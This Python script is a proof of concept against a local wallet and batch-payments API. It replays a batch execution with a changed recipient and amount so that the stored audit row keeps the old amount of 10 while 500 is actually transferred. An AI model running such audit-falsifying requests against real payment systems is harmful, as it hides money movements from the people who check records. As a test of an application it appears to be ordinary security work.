
import requests
import json
import sys

BASE_URL = "http://localhost:4000"

def log(msg):
    print(f"[ exploit ] {msg}")

def run_exploit():
    # Setup: Login
    username = "attacker_1"
    pin = "1234"
    requests.post(f"{BASE_URL}/users/", json={"username": username, "email": "att@test.com", "pin": pin})
    resp = requests.post(f"{BASE_URL}/users/token", data={"username": username, "password": pin})
    token = resp.json()["access_token"]
    headers = {"Authorization": f"Bearer {token}"}
    
    # Get Wallet
    resp = requests.get(f"{BASE_URL}/wallets/", headers=headers)
    wallets = resp.json()
    if not wallets:
        requests.post(f"{BASE_URL}/wallets/", headers=headers, json={"label": "Main"})
        wallet = requests.get(f"{BASE_URL}/wallets/", headers=headers).json()[0]
    else:
        wallet = wallets[0]
    
    # Fund wallet
    requests.post(f"{BASE_URL}/wallets/{wallet['id']}/deposit", headers=headers, json={"amount": 1000})

    # 1. Create Batch
    resp = requests.post(f"{BASE_URL}/batches/", headers=headers, json={"source_wallet_id": wallet['id']})
    batch_id = resp.json()["id"]
    log(f"Created Batch {batch_id}")

    # 2. EXECUTE CALL 1 (The 'Mistake')
    # Intention: Send 10 to a non-existent wallet (ID: 999999)
    # This will create the BatchRow record with amount=10, recipient=999999
    payload_1 = {
        "pin": pin,
        "items": [
            {"recipient_id": 999999, "amount": 10.0}
        ]
    }
    log("Attempting Batch with Invalid Recipient (Call 1)...")
    requests.post(f"{BASE_URL}/batches/{batch_id}/execute-dynamic", headers=headers, json=payload_1)
    
    # Verify Row Status
    batch_detail = requests.get(f"{BASE_URL}/batches/{batch_id}", headers=headers).json()
    row_0 = batch_detail["rows"][0]
    log(f"BatchRow[0] Created: Recipient={row_0['recipient_id']}, Amount={row_0['amount']}, Status={row_0['status']}")

    # 3. EXECUTE CALL 2 (The 'Fix' with Data Change)
    # Intention: User realizes mistake, changes Recipient to Self (valid) AND changes Amount to 500.0
    # Expected Logic: Should update the row or create new? Current logic reuses the index.
    payload_2 = {
        "pin": pin,
        "items": [
            {"recipient_id": wallet['id'], "amount": 500.0}
        ]
    }
    log("Retrying Batch with Modified Payload (Call 2: Recipient=Self, Amount=500)...")
    requests.post(f"{BASE_URL}/batches/{batch_id}/execute-dynamic", headers=headers, json=payload_2)

    # 4. Analyze Result
    batch_detail = requests.get(f"{BASE_URL}/batches/{batch_id}", headers=headers).json()
    row_0_final = batch_detail["rows"][0]
    
    log("--- INTEGRITY CHECK ---")
    log(f"BatchRow[0] (Audit Log) shows: Amount={row_0_final['amount']}")
    log(f"Payload sent (Actual Tx) was: Amount=500.0")
    
    if row_0_final['amount'] == 10.0 and row_0_final['status'] == 'SUCCESS':
        log("VULNERABILITY CONFIRMED: BatchRow shows 10.0, but we sent 500.0!")
        log(f"Transaction ID: {row_0_final['transaction_id']}")
    else:
        log("System behaved correctly.")

if __name__ == "__main__":
    run_exploit()
